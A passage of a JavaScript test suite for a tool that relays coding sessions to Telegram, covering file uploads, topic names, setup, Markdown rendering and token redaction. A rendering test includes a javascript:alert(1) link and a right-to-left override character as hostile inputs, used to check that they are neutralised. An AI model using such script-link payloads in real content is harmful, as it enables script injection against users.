    await things(3);
    s.shows([file("spin.gif", (() => { const b = like("image/gif", 400); b.writeUInt16LE(30, 6); b.writeUInt16LE(20, 8); return b; })()), file("a.png", png(10, 20)), file("b.png", png(20, 10)), file("c.csv", Buffer.from("a,b\n1,2\n")), file("d.zip", Buffer.from("PK\u0003\u0004zip"))], { text: "Several" });
    assert.deepEqual(await things(8), [
      "photo 60x90: Home, with *stars* and `a.b.example.org`", "video 320x240", "document report '1'.pdf: The report",
      "animation 30x20: Several", "album photo 10x20", "album photo 20x10", "album document c.csv", "album document d.zip",
    ]);
    assert.deepEqual(all().map((m) => m.sum), sums, "byte for byte");
    s.shows([], { page: { title: "Launch page", url: "https://claude.ai/artifact/1", what: "Artifact", again: true } });
    s.shows([], { page: { title: "claude.ai", url: "https://pages.example.org/2", what: "Report" } });
    await x.last(/Report/);
    assert.deepEqual(x.seen().filter((m) => /:/.test(m)).slice(-2), ["*Artifact, updated: *[Launch page](https://claude.ai/artifact/1)", "*Report · *`pages.example.org`*: *[claude.ai](https://pages.example.org/2)"]);
    await until(() => x.store.threads[0].kept.mine.length === all().length + 2, "all of them to count as the session's, so a reply to one goes there");
  });

  test("each goes in a way that Telegram takes, and what doesn't fit under a picture goes before it", async (t) => {
    const x = await shared(t), { tg, s, dir, topic } = x, shown = (x.core.shown = new FakeShown(dir)), things = (n) => until(() => tg.things(ADA, topic).length === n && tg.things(ADA, topic), `${n} of them; there are: ${tg.things(ADA, topic)}`);
    // Too large for a photo, but not for a smaller one; a strip, which would be too thin as one; and a picture that Telegram can't make anything of.
    s.shows([shown.add("large.png", { bytes: Buffer.concat([png(60, 90), Buffer.alloc(10e6)]), w: 6000, h: 9000, less: { type: "image/png", bytes: png(40, 60) } })]);
    await things(1);
    s.shows([shown.add("strip.png", { bytes: png(10, 300), w: 10, h: 300 })]);
    const broken = like("image/png", 300);
    broken.fill(255, 16, 24); // where its size would be
    s.shows([shown.add("broken.png", { bytes: broken, w: 30, h: 30 })]);
    s.shows([shown.add("sound.mp3", { type: "audio/mpeg" }), shown.add("film.webm", { type: "video/webm" })], { text: `${"Long. ".repeat(200)}\nEnd` });
    assert.deepEqual(await things(5), ["photo 40x60", "document strip.png", "document broken.png", "album document sound.mp3", "album document film.webm"]);
    assert.match(x.seen().at(-1), /^(?:Long\. ){200}End$/);
    assert.deepEqual(x.lines.filter((l) => /turned down/.test(l)), Array(2).fill("telegram: a file was turned down (BAD_FILE)"));
  });

  test("where there are no topics, the words under a picture begin with the session's name, and a reply to it goes there", async (t) => {
    const x = await setUp(t, { telegram: { topics: false } }), { tg } = x, s = await x.session(), other = await x.session("borea"), shown = (x.core.shown = new FakeShown(x.dir));
    s.shows([shown.add("a.png", { bytes: png(30, 40) }), shown.add("b.png", { bytes: png(40, 30) })], { text: `${"\t\u030a".repeat(120)}End` });
    other.shows([shown.add("c.pdf", { type: "application/pdf" })]);
    const all = await until(() => tg.things(ADA).length === 3 && tg.things(ADA), "all three");
    assert.match(all.find((m) => m.includes("30x40")), /^album photo 30x40: \*atlas\*\n.{500,}…$/su);
    assert.ok(all.includes("document c.pdf: *borea*"), all.join("\n"));
    const [, b] = tg.all(ADA).filter((m) => m.photo);
    tg.says(ADA, "The second one is better", { to: b });
    await until(() => s.messages().length, "the reply");
    assert.deepEqual([s.messages(), other.messages()], [["The second one is better"], []]);
  });

  test("a film that takes its time holds nobody up, and is there once, also if the first try is cut off", async (t) => {
    const x = await shared(t, { sid: "cedar", bridge: { files: 50, retry: 20 } }), { tg, s, dir } = x, things = () => tg.things(ADA, x.topic);
    let there;
    fs.writeFileSync(`${dir}/walk.mp4`, film(320, 240));
    tg.fault("sendVideo", "cut");
    tg.fault("sendVideo", new Promise((r) => { there = r; }));
    s.shows([`${dir}/walk.mp4`], { text: "The walk" });
    await until(() => tg.count("sendVideo") === 2, "the second try");
    void s.asks();
    await asked(x);
    s.says("That was the walk.");
    await x.last(/That was the walk/);
    assert.deepEqual([things(), x.store.threads[0].kept.later.length], [[], 1], "it's still on its way");
    there();
    await until(() => !x.store.threads[0].kept.later.length, "the end of that");
    assert.deepEqual([things(), tg.count("sendVideo")], [["video 320x240: The walk"], 2]);
    // When the session ends, what is on its way still is given up, and they hear of it.
    tg.fault("sendDocument", "silent");
    fs.writeFileSync(`${dir}/data.zip`, "PK");
    s.shows([`${dir}/data.zip`]);
    await until(() => tg.count("sendDocument"), "the upload");
    x.core.turnOff(s.s.sid);
    await x.last(/data\.zip \(2 bytes\) didn't get here any more\. It's on your computer\./);
    await until(() => !x.service.telegram.open.size || [...x.service.telegram.open.values()].every((m) => m === "getUpdates"), "the end of the upload");
  });

  test("a session that changes its name changes its topic's", async (t) => {
    const x = await setUp(t), { tg, service } = x, s = await x.session(), ref = s.ref(), name = () => tg.chats.get(ADA.id).topics.get(s.topic()).name;
    const card = { kind: "session", title: `A new\nname ${"x".repeat(200)}`, tool: "Example Tool", folder: "/work", state: "Ready" };
    await service.edit(ref, ref, card);
    await until(() => name() !== "atlas", "the name");
    assert.deepEqual([name(), name().length], [`A new name ${"x".repeat(116)}…`, 128]);
    const n = tg.count("editForumTopic");
    for (const state of ["Working", "Ready"]) {
      await service.edit(ref, ref, { ...card, state });
      await until(() => s.head().text.includes(state), "the state");
    }
    assert.equal(tg.count("editForumTopic"), n, "once is enough");
  });

  test("after a restart it goes on in the same topics, with the same people", async (t) => {
    const x = await shared(t), { tg, s, dir, topic } = x;
    s.says("Before.");
    s.done();
    await x.last(/Before/);
    x.chat.stop();
    const y = await setUp(t, { tg, dir }), again = await y.session();
    again.says("After.");
    again.done();
    await tg.wait(ADA, /After/, topic);
    tg.says(ADA, "Good", { topic });
    await until(() => again.messages().length, "the message");
    assert.deepEqual([again.topic(), tg.chats.get(ADA.id).topics.size, y.store.data.people.length], [topic, 1, 1]);
    // A session that ended while the daemon wasn't running is said to be over.
    y.chat.stop();
    const z = await setUp(t, { tg, dir });
    await z.session("borea");
    await until(() => tg.bots(ADA, topic).some((m) => /Not shared any more/.test(m.text)), "the word that it's over");
  });
});

// ---- drawing

const shown = (text, from = "tool") => {
  const m = draw({ kind: "text", from, text, title: "atlas" }), tg = new FakeTelegram(), got = tg.text(m.text, m.entities);
  assert.equal(got.text, m.text.trimEnd(), "it arrives as it was sent");
  return got;
};

test("Markdown becomes what Telegram can show, and only links can be tapped on", () => {
  const all = [
    ["# Title\n\ntext **b** _i_ ~~s~~ `c`", "*Title*\ntext *b* _i_ ~s~ `c`"],
    ["one\ntwo  \nthree\n\nfour", "one two\nthree\n\nfour"],
    ["- a\n- b\n  - c\n\n3. x\n4. y", "• a\n• b\n    • c\n\n3. x\n4. y"],
    ["- [ ] open\n- [x] done", "• ☐ open\n• ☑ done"],
    ["**bold `code` bold**", "*bold *`code`* bold*"],
    ["***both*** and **a _b_ c**", "*_both_* and *a _b_ c*"],
    ["> quoted\n> > twice `x`\n\nafter", "»quoted\ntwice `x`«\nafter"],
    ["```js\nlet a = 1;\n\n\tb();\n```\nthen", "```js|let a = 1;\n\n    b();|```\nthen"],
    ["before\n\n---\n\nafter", "before\n\n———\n\nafter"],
    ["| a | b |\n|---|--:|\n| 1 | 22 |\n| x |  |", "```|a   b\n─  ──\n1  22\nx|```"],
    ["| Name | What it is for |\n|---|---|\n| `a.sh` | It starts everything there is, one after the other |", "`a.sh`\nWhat it is for: It starts everything there is, one after the other"],
    ["[the docs](https://docs.example.org/a) https://example.org/b?c=1.", "[the docs](https://docs.example.org/a) https://example.org/b?c=1."],
    ["[a](./b.md) [b](javascript:alert(1)) [c](tg://resolve?domain=x) [s](ssh://git.example.org/a) [d](https://t.me/some_bot?start=1)", "a b c s d (`https://t.me/some_bot?start=1`)".replace(/`/g, "")],
    ["![a chart](https://example.org/c.png)", "[a chart](https://example.org/c.png)"],
    ["<b>no</b> &lt;i&gt; &amp;amp; \\*", "<b>no</b> <i> &amp; *"],
    ["Run /compact, ask @someone about #tag in README.md (or main.rs), node.js or a.json.", "Run `/compact`, ask `@someone` about `#tag` in `README.md` (or `main.rs`), node.js or a.json."],
    ["@**someone** and **main**.rs, foo.bar(), and/or, #1, 12:30, e.g. this", "`@someone` and `main.rs`, `foo.bar()`, and/or, #1, 12:30, e.g. this"],
    ["card 4111 1111 1111 1111, phone +49 151 1234 5678, a@example.org, 192.0.2.17:8080, $USD", "card `4111 1111 1111 1111`, phone `+49 151 1234 5678`, `a@example.org`, `192.0.2.17:8080`, `$USD`"],
    ["Type /slash-rc confirm 123456 or $slash-rc telegram pair, not/slash-rc", "Type `/slash-rc confirm 123456` or `$slash-rc telegram pair`, not/slash-rc"],
    ["a@b.io[p](https://example.org/p)https://example.org/a$~/bin(", "`a@b.io`[p](https://example.org/p)`https://example.org/a$~/bin(`"],
  ];
  for (const [text, want] of all) assert.equal(look(shown(text)), want);
  for (const [text] of all) for (const s of taps(shown(text))) assert.match(s, /https?:\/\//);
  assert.equal(look(shown("*as* `it` is, a.sh", "note")), "*as* `it` is, `a.sh`");
  assert.equal(look(shown("https://example.org#a@run.json:/bin and https://example.org/#a@run.json", "note")), "`https://example.org#a@run.json:/bin` and https://example.org/#a@run.json", "Telegram sees the end of the first one where it isn't");
  assert.equal(look(shown("npm test > a.sh", "step")), "`npm test > a.sh`");
});

test("more looks than a message can have are made fewer, and at last it is shown as it was written", () => {
  const names = shown(Array.from({ length: 160 }, (_, i) => `**b${i}** \`f${i}\``).join(" "));
  assert.ok(names.entities.length <= 100 && names.entities.every((e) => e.type === "code") && names.text.startsWith("b0 f0 b1 f1"));
  const links = Array.from({ length: 120 }, (_, i) => `[l${i}](https://e.org/${i})`).join("\n"), raw = shown(links);
  assert.deepEqual([raw.entities.length, raw.text], [1, links]);
  assert.deepEqual([1000, 1100].map((n) => shown(`${"\t".repeat(n)}x`, "step").text.length), [4001, 1101], "tabs take less room where there is little");
  assert.throws(() => draw({ kind: "text", from: "note", text: "\u202e" }), { never: true });
  assert.throws(() => draw({ kind: "text", from: "note", text: "x".repeat(4097) }), { never: true });
});

test("whatever a tool writes, Telegram would take it, and nothing but links could be tapped on", () => {
  const bits = ["**", "*", "_", "~~", "`", "```", "```js\n", "\n```\n", "\n", "\n\n", "\n- ", "\n1. ", "\n> ", "\n# ", "\n---\n", "| a | b |\n|---|--:|\n| 1 | 2 |\n", "[x](https://docs.example.org/a)", "[t](https://t.me/abc)", "[r](./README.md)", "<b>", "&lt;", "&#x202e;", "\\*", "\t", " ", " ", " ", " ", "a", "word", "README.md", "main.rs", "@someone", "/stop", "/slash-rc confirm 123456", "~/bin", "/work/atlas", "#tag", "#1", "$HOME", "$USD", "a@example.org", "192.0.2.17", "+4915112345678", "+491511234", "4111 1111 1111 1111", "4111111111111111", "4111  1111 1111  1111", "EQ_not_a_real_address_not_a_real_address_not_a_r", "UQ+not/a/real/address+not/a/real/address+not/a/r", "a@run.json", "☃.net", "✅.Next", "उदाहरण.भारत", "#·tag", "x\ufeff.sh", "tg://resolve?domain=x", "https://example.org", "(see x.sh)", "“run.sh”", "node.js", "e\u030a", "日本語", "👩‍💻", "\ud83d", "\u202e", "\u2028", "\0", "⟦U+202E right-to-left override⟧", "- [ ] ", "12:30", ".", ",", ":", "/", "@", "#", "(", ")", "[", "]", "|"];
  let seed = 7;
  const random = () => { seed = (seed + 0x6d2b79f5) | 0; let n = Math.imul(seed ^ (seed >>> 15), 1 | seed); n = (n + Math.imul(n ^ (n >>> 7), 61 | n)) ^ n; return ((n ^ (n >>> 14)) >>> 0) / 4294967296; };
  for (let i = 0; i < 600; i++) {
    const text = Array.from({ length: 1 + Math.floor(random() * (i % 9 ? 14 : 300)) }, () => bits[Math.floor(random() * bits.length)]).join("").slice(0, 3500);
    for (const from of ["tool", "computer", "note", "step"]) {
      let m;
      try { m = shown(text, from); } catch (e) { if (e.never && !text.replace(/[\s\u202e\u2028]/g, "")) continue; throw Object.assign(e, { message: `${e.message} in ${from} ${JSON.stringify(text)}` }); }
      for (const e of m.taps) assert.match(m.text.slice(Math.max(0, e.offset - 9), e.offset + e.length), /https?:\/\//, `${from}: ${JSON.stringify(text)}`);
    }
  }
});

test("pieces that look in some way are put together as Telegram wants them", () => {
  const bold = (...of) => ({ type: "bold", of }), code = (...of) => ({ type: "code", of });
  assert.deepEqual(compose([bold("a", bold("b"), code("c"), " ", code("d")), bold(" ")]), { text: "abc d ", entities: [{ type: "bold", offset: 0, length: 2 }, { type: "code", offset: 2, length: 1 }, { type: "code", offset: 4, length: 1 }] });
  assert.deepEqual(compose(["\ud83d", "\r\nx\u0007"]).text, "\ufffd\nx\ufffd");
  assert.deepEqual(detect("see a.sh and https://example.org/a.sh, not b.js", []).map((e) => e.type), ["url", "url"], "the stand-in finds what Telegram would");
});

// ---- setting it up

test("the steps fit in a terminal, and a token is told from anything else", () => {
  const steps = setup.steps({ computer: "desk", command: "slash-rc" }), [field, phone] = setup.fields;
  assert.ok(steps.every((l) => l.length <= 130));
  const name = steps.find((l) => /_bot$/.test(l)).trim();
  assert.match(name, /^[A-Za-z][A-Za-z0-9_]{4,31}$/);
  assert.notEqual(name, setup.steps({}).find((l) => /_bot$/.test(l)).trim(), "another one each time");
  assert.doesNotMatch(steps.join(), /desk/);
  assert.deepEqual([field.key, field.secret, ...[TOKEN, "12345", "@slash_rc_example_bot", `bot${TOKEN}`, "12345:short"].map((v) => field.looks.test(v))], ["token", true, true, false, false, false, false]);
  assert.deepEqual([phone.key, !!phone.secret, ...["yes", "No", "y", "", "iPhone", "yes or no"].map((v) => phone.looks.test(v))], ["android", false, true, true, true, false, false, false]);
});

test("once paired, they hear what a locked phone can show, and where their phone's app has the setting for it", () => {
  for (const [android, where] of [["Yes", /^choose the three dots at its top, then Mute, Customize, and switch Message Preview off\.$/], ["n", /^on an iPhone, tap the bot's name at its top, then Mute, Customize, and under Message Preview choose Always Off\.$/]]) {
    const [what, how, ...more] = setup.after({ token: TOKEN, android });
    assert.match(what, /^On a locked phone, a notification can show how a message begins, commands in prompts included\. To switch that off for this chat:$/);
    assert.match(how, where);
    assert.deepEqual([more, [what, how].filter((l) => l.length > 130)], [[], []]);
  }
});

test("all of it in a terminal, from the steps to somebody who is paired", async (t) => {
  const { tg, chat } = await connect(t, { Service, known: [] }), said = [], sent = [];
  const number = async () => { tg.says(ADA, "/start"); return /\d{3} \d{3}/.exec((await tg.wait(ADA, /^Your number is/)).text)[0]; };
  const ask = async (label) => (/token/.test(label) ? TOKEN : /Android/.test(label) ? "no" : number());
  const send = async (_, route, body) => { sent.push([route, body]); return route.endsWith("/pair") ? chat.pair() : route.endsWith("/confirm") ? chat.confirm(body.code) : {}; };
  const get = async () => ({ setup: { ...setup, check: (values, how) => setup.check(values, { ...how, url: tg.url }) } });
  await walkThrough("telegram", { print: (l = "") => said.push(l), command: "slash-rc", computer: "desk", ask, get, start: async () => {}, send });
  assert.deepEqual(sent[0], ["/local/chat/telegram/account", { account: ACCOUNT }]);
  const end = said.slice(said.indexOf("Telegram is set up."));
  for (const [i, what] of [/^Telegram is set up\.$/, /^$/, /^In Telegram, open your private chat with slash-rc \(@slash_rc_example_bot\): https:\/\/t\.me\/slash_rc_example_bot$/, /^Send it any message\./, /^Then type that number here\./, /^Paired: Ada in Telegram\./, /^On a locked phone, /, /^on an iPhone, /, /^Now type \/slash-rc telegram in a session/].entries()) assert.match(end[i], what);
  assert.doesNotMatch(said.join("\n"), /not-a-real/);
  assert.deepEqual(tg.wrong, []);
});

test("setting up tries the token and gives the bot what it needs, and nothing else", async (t) => {
  const tg = await FakeTelegram.start({ topics: false });
  t.after(() => tg.close());
  assert.deepEqual(await setup.check({ token: TOKEN }, { url: tg.url }), ACCOUNT);
  const { has_topics_enabled, allows_users_to_create_topics, ...others } = tg.me;
  assert.deepEqual([has_topics_enabled, allows_users_to_create_topics], [true, false]);
  assert.deepEqual(Object.entries(others).filter(([k, v]) => /^(can|supports)_/.test(k) && v), [], "it can do nothing in groups, for others or for businesses");
  assert.deepEqual([tg.profile.commands.map((c) => c.command), tg.picture, tg.count("getUpdates"), tg.wrong], [["stop", "delete"], true, 0, []]);
  assert.doesNotMatch(JSON.stringify(tg.profile), /desk/);
  await setup.check({ token: TOKEN }, { url: tg.url });
  assert.equal(tg.count("setMyProfilePhoto"), 1, "a picture that is there stays");
});

test("on an Android phone there are no threads, and where Telegram doesn't do as it's told, they hear how they can", async (t) => {
  const tg = await FakeTelegram.start(), said = [], check = (android) => setup.check({ token: TOKEN, android }, { say: (l) => said.push(l), url: tg.url, ms: { ...FAST, call: 3000 } });
  t.after(() => tg.close());
  for (const [answer, threads, commands] of [["yes", false, ["stop"]], ["No", true, ["stop", "delete"]], ["Y", false, ["stop"]], ["n", true, ["stop", "delete"]]]) {
    assert.deepEqual(await check(answer), ACCOUNT);
    assert.deepEqual([tg.me.has_topics_enabled, tg.profile.commands.map((c) => c.command), said], [threads, commands, []]);
  }
  // It can take a moment until Telegram says so, too.
  tg.lag = 3;
  await check("yes");
  assert.deepEqual([tg.me.has_topics_enabled, said], [false, []]);
  tg.lag = Infinity;
  await check("no");
  assert.match(said.join(" "), /^Telegram didn't switch threads on for this bot, so all of your sessions will be in one chat\. To change that, open @BotFather's app \(https:\/\/t\.me\/botfather\?startapp\), choose the bot, and switch Threaded Mode on in its settings\.$/);
  assert.ok(said.every((l) => l.length <= 130));
  [tg.me.has_topics_enabled, tg.lag] = [true, Infinity];
  said.length = 0;
  await check("yes");
  assert.match(said.join(" "), /^Telegram didn't switch threads off for this bot, so each session will have a thread\. .* switch Threaded Mode off in its settings\.$/);
  assert.deepEqual(tg.wrong, []);
});

test("what can go wrong while setting up is said in a sentence, without the token", async (t) => {
  const tg = await FakeTelegram.start(), check = (token = TOKEN) => setup.check({ token }, { url: tg.url }), fails = async (what, token) => {
    const e = await check(token).then(() => assert.fail("it worked"), (x) => x);
    assert.match(e.message, what);
    assert.doesNotMatch(`${e.message} ${e.stack} ${JSON.stringify(e)} ${e.cause}`, /not-a-real/);
  };
  t.after(() => tg.close());
  await fails(/^Telegram doesn't know this token\. Copy it again: send @BotFather \/token and choose the bot\.$/, "12345:another-token-that-is-not-a-real-one");
  await fails(/^Telegram doesn't know this token/, "12345:not-a-real-one");
  tg.webhook = "https://bot.example.org/hook";
  await fails(/^Another program uses this bot already\. Make a new one for this computer: send @BotFather \/newbot\.$/);
  tg.webhook = "";
  tg.slowDown("getMe", 7);
  await fails(/^Telegram asks to wait 7 seconds\. Try again then\.$/);
  tg.fault("getMe", [500, "Internal Server Error"]);
  await fails(/^Telegram didn't take that \(HTTP_500\)\. Try again in a minute\.$/);
  // What isn't needed for it to work isn't a reason to stop, and one setting that is refused doesn't cost the others.
  for (const m of ["setMySettings", "setMyCommands", "setMyDescription", "setMyShortDescription", "setMyProfilePhoto"]) tg.fault(m, [400, "Bad Request: not here"]);
  assert.deepEqual(await check(), ACCOUNT);
  assert.deepEqual([tg.me.has_topics_enabled, tg.me.allows_users_to_create_topics, tg.me.can_join_groups], [true, false, false]);
  tg.down = true;
  await fails(/^Telegram can't be reached from this computer\. Check its internet connection: some networks don't let Telegram through\.$/);
  assert.deepEqual(tg.wrong, []);
});

test("an error says nothing of the token, whatever happens to a request", async (t) => {
  const tg = await FakeTelegram.start(), telegram = new Telegram(TOKEN, { url: tg.url }), fails = async (code) => {
    const e = await telegram.call("getMe").then(() => assert.fail("it worked"), (x) => x);
    assert.equal(e.code, code);
    assert.doesNotMatch(`${e.message} ${e.stack} ${JSON.stringify(e)} ${e.cause}`, /not-a-real|127\.0\.0\.1/);
  };
  t.after(() => tg.close());
  tg.fault("getMe", "cut");
  await fails("UND_ERR_SOCKET");
  tg.fault("getMe", [400, `Bad Request: can't parse ${TOKEN}`]);
  await fails("HTTP_400");
  telegram.url = "http://127.0.0.1:1";
  await telegram.call("getMe").then(() => assert.fail("it worked"), (e) => { assert.equal(e.network, true); assert.doesNotMatch(`${e.message} ${e.stack} ${e.cause}`, /not-a-real/); });
});

test("what time it is at Telegram's isn't taken from an answer that this computer slept over", async (t) => {
  let off = 0;
  const tg = await FakeTelegram.start({ skew: 3 * HOUR }), telegram = new Telegram(TOKEN, { url: tg.url, now: () => Date.now() + off });
  t.after(() => tg.close());
  assert.equal(telegram.skew, null);
  await telegram.call("getMe");
  assert.ok(Math.abs(telegram.skew - 3 * HOUR) < 1500);
  tg.fault("getMe", "late");
  const late = telegram.call("getMe");
  await sleep(20);
  off = 10 * 60e3; // it wakes up: ten minutes have gone by, but not by the clock that measures how long something takes
  tg.skew += off;
  await late;
  assert.equal(telegram.skew, null, "nobody knows until the next answer");
  await telegram.call("getMe");
  assert.ok(Math.abs(telegram.skew - 3 * HOUR) < 1500);
});

test("each answer makes it clearer what time it is at Telegram's, and one that was on its way for long changes nothing", async (t) => {
  let off = 0;
  const tg = await FakeTelegram.start({ skew: 3 * HOUR }), telegram = new Telegram(TOKEN, { url: tg.url, now: () => Date.now() + off }), { ms } = telegram;
  t.after(() => tg.close());
  // How far off it is after an answer at that point of a second. Dates are in whole ones.
  const after = async (point, method = "getMe", args = {}) => {
    const wait = point - (tg.now() % 1000);
    tg.skew += wait;
    off += wait;
    await telegram.call(method, args);
    return Math.abs(telegram.skew - (tg.skew - off));
  };
  tg.late = 300;
  telegram.ms = { ...ms, sure: 200 };
  tg.fault("getMe", "late");
  await after(500);
  assert.equal(telegram.skew, null, "the first one says it only if it was quick");
  telegram.ms = ms;
  assert.ok((await after(100)) < 600);
  for (const [method, args] of [["getMe"], ["getUpdates", { timeout: 0, allowed_updates: ["message"] }], ["getUpdates", { timeout: 10, allowed_updates: ["message"] }]]) {
    tg.fault(method, "late");
    const wrong = await after(900, method, args);
    assert.ok(wrong < 300, `${wrong} ms after ${method}`);
  }
  await after(950);
  const wrong = await after(20);
  assert.ok(wrong < 150, `${wrong} ms`);
  off += 1500; // somebody sets this computer's clock, by so little that it doesn't show at once
  assert.ok((await after(500)) < 600);
  off += 3000; // by more, and what was known goes, also if the next answer says next to nothing: that of a request for news that waited for long
  telegram.compare(-Infinity, Infinity, telegram.now() - performance.now());
  assert.equal(telegram.skew, null);
  assert.ok((await after(500)) < 600);
});

test("it is one of the chat apps that this version comes with", async () => {
  const chats = new Chats({ config: structuredClone(DEFAULTS), computer: "desk", folder: tempDir() });
  await chats.use(new Core({ config: structuredClone(DEFAULTS), computer: "desk", devices: chats.devices }));
  assert.equal((await load("telegram")).Service, Service);
  assert.deepEqual(chats.status().telegram, { configured: false });
  await chats.setUp("telegram", ACCOUNT);
  assert.deepEqual(chats.status().telegram, { configured: true, state: "off", text: "Not connected: nothing is shared with it right now.", bot: "slash-rc", where: "@slash_rc_example_bot", url: "https://t.me/slash_rc_example_bot" });
  chats.stop();
});
